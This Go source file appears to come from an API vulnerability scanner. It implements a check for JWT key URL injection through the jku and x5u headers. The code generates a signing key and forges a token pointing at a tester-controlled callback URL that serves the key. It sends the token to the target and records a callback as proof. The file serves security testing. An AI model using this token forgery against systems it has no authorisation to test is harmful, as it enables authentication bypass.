// Package callbackcheck runs the JWT key URL injections (jku, x5u) against a
// callback endpoint: the forged token points at it, and the target requesting
// that URL confirms the injection.
package callbackcheck

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/cerberauth/harnessx"
	"github.com/cerberauth/harnessx/callback"
	jwtpkg "github.com/cerberauth/jwtop/jwt"
	jwtopcheckbase "github.com/cerberauth/jwtop/jwt/crack/checkbase"
	"github.com/cerberauth/vulnapi/finding"
	"github.com/cerberauth/vulnapi/scan"
	"github.com/cerberauth/vulnapi/scan/broken_authentication/jwt/checkbase"
	jwtlib "github.com/golang-jwt/jwt/v5"
)

const noEndpoint = "no callback endpoint configured"

// Injection is a token header making the target fetch a key from a URL.
type Injection struct {
	// Header is the name of the token header, e.g. "jku".
	Header string
	// Path and ContentType are those of the key document.
	Path        string
	ContentType string
	// Forge returns token signed with key, its header pointing at keyURL, and
	// the key document to serve there.
	Forge func(token string, method jwtlib.SigningMethod, key any, keyURL string) (forged string, document []byte, err error)
}

// New returns the vulnapi check running injection, described by the jwtop check
// base.
func New(base harnessx.Check, injection Injection) harnessx.Check {
	check := harnessx.Check{
		ID:          base.ID,
		Name:        base.Name,
		Description: base.Description,
		Tags:        base.Tags,
		Findings:    base.Findings,
		Cost:        base.Cost,
		// the callback is the proof
		Confidence: harnessx.ConfidenceConfirmed,
		Scope:      harnessx.ScopePerResource,
		DependsOn:  []harnessx.CheckID{checkbase.ProbeCtxCheckID, jwtopcheckbase.CheckIDBaseline},
	}

	skipUnlessJWT := scan.AuthJWT.Skip()
	check.Skip = harnessx.SkipResourceWhen(func(ctx context.Context, target harnessx.Target, resource harnessx.Resource, store harnessx.ResultStore) string {
		if reason := skipUnlessJWT.EvalResource(ctx, target, resource, store); reason != "" {
			return reason
		}
		if scan.GetTargetOptions(target).Callback == nil {
			return noEndpoint
		}
		pctx, ok := probeContext(store, resource.ID)
		if !ok {
			return "no token to inject into"
		}
		if !pctx.IsAsymmetric {
			return injection.Header + " injection not applicable for " + pctx.Alg
		}
		return ""
	})

	check.RunResource = func(ctx context.Context, target harnessx.Target, resource harnessx.Resource, store harnessx.ResultStore) (harnessx.Result, error) {
		options := scan.GetTargetOptions(target)
		pctx, ok := probeContext(store, resource.ID)
		if !ok || options.Callback == nil {
			return harnessx.Result{Err: errors.New(string(check.ID) + ": missing probe context")}, nil
		}
		baseline, ok := store.GetForResource(jwtopcheckbase.CheckIDBaseline, resource.ID)
		if !ok || baseline.Err != nil || baseline.Skipped {
			return harnessx.Result{Skipped: true, SkipReason: "no baseline response"}, nil
		}
		// the pack reads the baseline of a single target
		baseline.ResourceID = ""

		url, id := options.Callback.NewToken(string(check.ID), resource.ID)
		forged, err := prepare(options.Callback, id, url+injection.Path, pctx, injection)
		if err != nil {
			return harnessx.Result{Err: fmt.Errorf("%s: %w", check.ID, err)}, nil
		}

		sent, err := jwtopcheckbase.SendToken(ctx, harnessx.Target{URL: resource.URL, Data: pctx}, harnessx.NewStaticResultStore(baseline), forged, nil)
		if err != nil || sent.Err != nil {
			return sent, err
		}

		hit, ok := callback.WaitReceived(ctx, options.Callback, id, options.CallbackWait)
		if !ok {
			return harnessx.Result{}, nil
		}

		probed, _ := harnessx.DataAs[jwtopcheckbase.ProbeResult](sent)
		snapshot, _ := harnessx.DataAs[harnessx.Snapshot](baseline)
		rejected, _ := snapshot.Data.(*harnessx.Exchange)
		return harnessx.DataResult(&finding.Finding{
			Parameter:        injection.Header,
			Exchange:         probed.Exchange,
			BaselineExchange: rejected,
			Extra: map[string]string{
				"callback_time":    hit.Time.UTC().Format(time.RFC3339),
				"callback_source":  hit.RemoteAddr,
				"callback_request": hit.Method + " " + hit.Path,
				"token_accepted":   strconv.FormatBool(probed.Vulnerable),
			},
		}), nil
	}
	return check
}

func probeContext(store harnessx.ResultStore, resourceID string) (*jwtopcheckbase.ProbeCtx, bool) {
	result, ok := store.GetForResource(checkbase.ProbeCtxCheckID, resourceID)
	if !ok {
		return nil, false
	}
	return harnessx.DataAs[*jwtopcheckbase.ProbeCtx](result)
}

// prepare forges the token pointing at keyURL and has collector serve the key.
func prepare(collector callback.Collector, id, keyURL string, pctx *jwtopcheckbase.ProbeCtx, injection Injection) (string, error) {
	method, err := jwtpkg.ParseSigningMethod(pctx.Alg)
	if err != nil {
		return "", err
	}
	key, err := jwtpkg.GenerateKey(method)
	if err != nil {
		return "", err
	}
	forged, document, err := injection.Forge(pctx.TokenString, method, key, keyURL)
	if err != nil {
		return "", err
	}

	err = collector.Handle(id, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", injection.ContentType)
		_, _ = w.Write(document)
	}))
	// a collector run by the user records the request but serves no key
	if err != nil && !errors.Is(err, callback.ErrHandleUnsupported) {
		return "", err
	}
	return forged, nil
}

// TokenHeader decodes the header of token into v.
func TokenHeader(token string, v any) error {
	encoded, _, _ := strings.Cut(token, ".")
	header, err := base64.RawURLEncoding.DecodeString(encoded)
	if err != nil {
		return err
	}
	return json.Unmarshal(header, v)
}
